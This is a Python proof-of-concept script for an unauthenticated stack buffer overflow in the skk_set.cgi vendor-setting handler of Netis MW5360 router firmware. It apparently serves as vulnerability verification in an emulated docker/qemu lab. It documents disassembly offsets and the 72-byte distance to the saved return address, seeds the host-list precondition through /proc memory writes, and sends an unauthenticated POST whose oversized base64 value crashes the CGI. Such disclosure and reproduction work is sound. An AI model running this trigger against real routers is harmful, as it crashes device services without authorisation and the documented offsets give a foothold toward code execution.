#!/usr/bin/env python3
"""VULN-mw5360-47 — Netis Systems MW5360 V1.0.1.7563 unauthenticated stack
buffer overflow in skk_set.cgi via the br_host_vendor_set handler
(set_br_host_vendor 0x418f94).  CWE-121 -> SIGSEGV.

Reachability (netis.cgi.mips, MIPS32-LE, base 0x400000):

  POST /cgi-bin/skk_set.cgi  mode_name=skk_set&br_host_vendor_set=1
       &mac=<MAC>&vendor=<base64>
    -> skk_set 0x419790 -> loop_set 0x4193b4 (CGI_SET_FUNC_MAP 0x43b2a0,
       entry name "br_host_vendor_set" @0x37b7c8, handler 0x418f94)
    -> set_br_host_vendor 0x418f94

set_br_host_vendor (frame 0x78, saved $ra at $fp+0x74, saved $fp at $fp+0x70):

    00418ff4..00419000  str2mac(get_form_value(params,"mac"), $fp+0x24)
    00419008..0041901c  find_nHost($fp+0x24, host_list /* *(u32*)0x43d5d4 */)
    0041902c            if result == 0 -> return 1
    00419040..0041904c  Base64decode($fp+0x2c, get_form_value(params,"vendor"))
    00419054..00419074  snprintf(host+0x34, 0x20, "%s", $fp+0x2c)
    004190a8..004190c0  epilogue: lw $ra, 0x74($sp); jr $ra

The Base64decode destination is the stack slot at $fp+0x2c; the saved $ra sits
0x48 = 72 bytes above it.  Base64decode has no length limit, so a form value
decoding to more than 72 bytes overwrites $fp, $ra and the caller frame and
the handler dies on return (the CGI's own SIGSEGV handler writes
"./skk_set.cgi(segv_handler+0x40)[0x4071d0]" to /var/log/boa.log).

Precondition: find_nHost(mac, host_list) must be non-zero, i.e. the host list
shared-memory segment (global 0x43d5d4 -> SysV shm /SYSV00004fd9, count at
+0xb0, records at +0xb4 stride 0x60, MAC at record+4) must contain one entry
whose MAC is the `mac` form value.  On the device that list is filled by
update_br_hosts() reading /sys/module/br_host/parameters/show_host (kernel
module br_host).  The qemu-user lab has no such kernel module, so the list is
empty there; the PoC therefore seeds one record (MAC 02:11:22:33:44:55) into
the shared-memory segment through `docker exec` + /proc/<boa-pid>/mem before
the trigger.  This lab-only seeding emulates the precondition the device
satisfies whenever any LAN client is in the host list; it is reported as such
in the report (precondition + boundary section).

Checks in this PoC (all must hold for PASS):
  1. baseline: /var/log/boa.log has no segv_handler line; login_flag=0;
  2. precondition (unseeded): POST ...&mac=02:11:22:33:44:55&vendor=b2s= ->
     ["1"] (find_nHost fails), no segv, no crash;
  3. seed the host list (lab-only, docker exec) and confirm the seeded MAC
     shows up in skk_get app=arpList;
  4. control: same POST with vendor=base64("ok") (3 bytes decoded, inside the
     72-byte slot) -> ["SUCCESS"] and no segv_handler line;
  5. trigger: vendor=base64("B"*300) -> HTTP 200 with an EMPTY body and
     boa.log gains "./skk_set.cgi(segv_handler+0x40)[0x4071d0]";
  6. boa is still alive: GET /login.html -> 200.

Usage:
    python3 poc/vuln-mw5360-47-stkof-br-host-vendor.py --target http://127.0.0.1:56599
"""
import argparse
import base64
import json
import os
import re
import subprocess
import sys
import traceback
import urllib.error
import urllib.parse
import urllib.request

SKKSET = "/cgi-bin/skk_set.cgi"
STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
ARPLIST_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=arpList"
SEGV_SET_MARK = "skk_set.cgi(segv_handler"
MAC = "02:11:22:33:44:55"
MAC_BYTES_ESCAPED = r"\002\021\042\063\104\125"   # 02 11 22 33 44 55
VENDOR_SHORT_B64 = base64.b64encode(b"ok").decode()   # "b2s="
TRIGGER_LEN = 300                                       # decoded bytes -> 400 b64 chars


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=20):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, f"<request failed: {e}>"


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: find the docker container whose published port is `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, timeout=10)
    except Exception as e:
        return None, f"docker ps failed: {e}"
    out = (r.stdout or b"").decode("utf-8", "replace")
    for line in out.splitlines():
        if f":{port}->" in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, timeout=20)
        out = (r.stdout or b"") + (r.stderr or b"")
        return r.returncode, out.decode("utf-8", "replace")
    except Exception as e:
        return 1, f"docker exec failed: {e}"


def boa_log(container):
    _, out = dexe(container, "cat /var/log/boa.log 2>/dev/null")
    return out


def br_host_set_post(base, vendor_b64, mac=MAC, timeout=20):
    data = urllib.parse.urlencode({
        "mode_name": "skk_set",
        "br_host_vendor_set": "1",
        "mac": mac,
        "vendor": vendor_b64,
    }).encode()
    return http_request(f"{base}{SKKSET}", method="POST",
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                        data=data, timeout=timeout)


def boa_shm(container):
    """Lab helper: locate the boa qemu process and its SysV shm mapping.

    Returns (pid, base_int, line) or (None, None, reason)."""
    script = r'''
for p in /proc/[0-9]*; do
  [ "$p" = "/proc/$$" ] && continue
  c=$(tr "\0" " " < $p/cmdline 2>/dev/null)
  case "$c" in "/qemu-mipsel-static /bin/boa"*) pid=${p#/proc/}; break;; esac
done
[ -n "$pid" ] || { echo "NOPID"; exit 3; }
echo "PID $pid"
grep SYSV /proc/$pid/maps
'''
    rc, out = dexe(container, script)
    m = re.search(r"^PID (\d+)$", out, re.M)
    if not m:
        return None, None, f"boa pid not found rc={rc} out={out[-200:]!r}"
    pid = int(m.group(1))
    for ln in out.splitlines():
        mm = re.match(r"^([0-9a-f]+)-([0-9a-f]+)\s+\S+\s+\S+\s+\S+\s+\d+\s+\S*SYSV", ln)
        if not mm:
            continue
        start, end = int(mm.group(1), 16), int(mm.group(2), 16)
        if end - start == 0x4000:
            return pid, start, ln.strip()
    return None, None, f"no 0x4000 SysV shm mapping in pid {pid}: {out[-300:]!r}"


def seed_host(container, pid, base):
    """Lab helper: write one host record into the br_host shared-memory list.

    Layout (from libapmib __find_nHost 0x2210c / update_br_hosts 0x2236c):
    count at +0xb0, records at +0xb4 stride 0x60, MAC at record+4.
    """
    script = (
        "printf '\\001\\000\\000\\000' | dd of=/proc/%d/mem bs=1 seek=%d conv=notrunc 2>/dev/null; "
        "printf '%s' | dd of=/proc/%d/mem bs=1 seek=%d conv=notrunc 2>/dev/null; "
        "dd if=/proc/%d/mem bs=1 skip=%d count=16 2>/dev/null | od -An -tx1 -v"
    ) % (pid, base + 0xb0, MAC_BYTES_ESCAPED, pid, base + 0xb8, pid, base + 0xb0)
    rc, out = dexe(container, script)
    want = "01 00 00 00 00 00 00 00 02 11 22 33 44 55"
    flat = " ".join(out.split())
    return (want in flat), flat[:200]


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print(f"REPRO_VERDICT: {verdict} {evidence}")
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def json_field(body, key):
    m = re.search(r'"' + re.escape(key) + r'"\s*:\s*"([^"]*)"', body)
    return m.group(1) if m else None


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None, help="lab docker container name (auto-detected)")
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = f"http://{host}:{port}"
    print(f"target={base} nonce={nonce() or '-'}")

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print(f"[FAIL] find container for port {port}: {why}")
            finish("UNVERIFIED", f"cannot locate lab container publishing port {port}: {why}")
    print(f"container={container}")

    checks = Checks()

    # --- 1. baseline ---------------------------------------------------------
    log0 = boa_log(container)
    n0 = log0.count("segv_handler")
    checks.add("baseline: boa.log has no segv_handler line", n0 == 0,
               f"segv_count={n0}")

    st, body = http_request(f"{base}{STATE_QUERY}")
    lf = json_field(body, "login_flag") or "?"
    checks.add("unauthenticated context: skk_get routerState login_flag=0 (no cookie sent)",
               st == 200 and lf == "0", f"HTTP {st} login_flag={lf}")

    # --- 2. precondition control: unseeded host list -> find_nHost fails -----
    st, body = br_host_set_post(base, VENDOR_SHORT_B64)
    checks.add("precondition: unseeded host list -> br_host_vendor_set POST returns "
               "[\"1\"] (find_nHost failed), no SUCCESS",
               st == 200 and body.strip() == '["1"]' and '"SUCCESS"' not in body,
               f"HTTP {st} body={body[:60]!r}")

    # --- 3. seed the host list (lab-only) ------------------------------------
    pid, shm_base, info = boa_shm(container)
    if pid is None:
        finish("UNVERIFIED", f"lab seeding failed: {info}")
    print(f"boa pid={pid} shm_base=0x{shm_base:x} map={info}")
    ok, readback = seed_host(container, pid, shm_base)
    checks.add("lab seeding: one host record (MAC %s) written into the br_host shm list" % MAC,
               ok, f"shm@0x{shm_base:x} readback={readback}")

    st, body = http_request(f"{base}{ARPLIST_QUERY}")
    arp_needle = '"arp_mac":"%s"' % MAC
    checks.add("seeded host is listed by skk_get app=arpList (arp_mac=%s)" % MAC,
               st == 200 and arp_needle in body,
               "HTTP %d arp_mac_present=%s" % (st, arp_needle in body))
    log1 = boa_log(container)
    n1 = log1.count("segv_handler")
    checks.add("seeding + arpList leave boa.log without segv_handler", n1 == n0,
               f"segv_count {n0}->{n1}")

    # --- 4. control: short vendor -> SUCCESS, no crash -----------------------
    st, body = br_host_set_post(base, VENDOR_SHORT_B64)
    checks.add("control: vendor=base64('ok') (3 decoded bytes, inside the 72-byte slot) "
               "-> [\"SUCCESS\"]",
               st == 200 and '"SUCCESS"' in body,
               f"HTTP {st} body={body[:60]!r}")
    log2 = boa_log(container)
    n2 = log2.count("segv_handler")
    checks.add("control: short vendor adds no segv_handler to boa.log", n2 == n1,
               f"segv_count {n1}->{n2}")

    # --- 5. trigger: vendor = base64(300 * 'B') ------------------------------
    trig_b64 = base64.b64encode(b"B" * TRIGGER_LEN).decode()
    st, body = br_host_set_post(base, trig_b64)
    checks.add("trigger: vendor = base64('B'*%d) (%d decoded bytes) -> HTTP 200 with an "
               "EMPTY body (CGI dies mid-request)" % (TRIGGER_LEN, TRIGGER_LEN),
               st == 200 and body.strip() == "",
               f"HTTP {st} body={body[:60]!r}")
    log3 = boa_log(container)
    n3 = log3.count("segv_handler")
    tail = " | ".join(log3.strip().splitlines()[-2:])
    checks.add("trigger: boa.log records skk_set.cgi segv_handler (SIGSEGV)",
               n3 > n2 and SEGV_SET_MARK in log3,
               f"segv_count {n2}->{n3} tail={tail[:200]}")

    # --- 6. boa is still alive -----------------------------------------------
    st, _ = http_request(f"{base}/login.html")
    checks.add("boa still serving /login.html (only the CGI dies)", st == 200,
               f"HTTP {st}")

    if args.json:
        print(json.dumps({"checks": checks.items, "container": container,
                          "shm_base": hex(shm_base)}, ensure_ascii=False, indent=2))

    ev = ("unauthenticated POST /cgi-bin/skk_set.cgi br_host_vendor_set=1&mac=" + MAC +
          "&vendor=<base64('B'*300)> -> HTTP 200 empty body, boa.log gains "
          "'./skk_set.cgi(segv_handler+0x40)[0x4071d0]' (set_br_host_vendor 0x418f94: "
          "Base64decode into $fp+0x2c, saved $ra at $fp+0x74 only 72 bytes above); "
          "control vendor=base64('ok') -> [\"SUCCESS\"] no segv; precondition "
          "find_nHost satisfied by a host record seeded into the br_host shm list "
          "(lab has no br_host kernel module); login_flag=0")
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", f"PoC 异常: {type(e).__name__}: {e}")
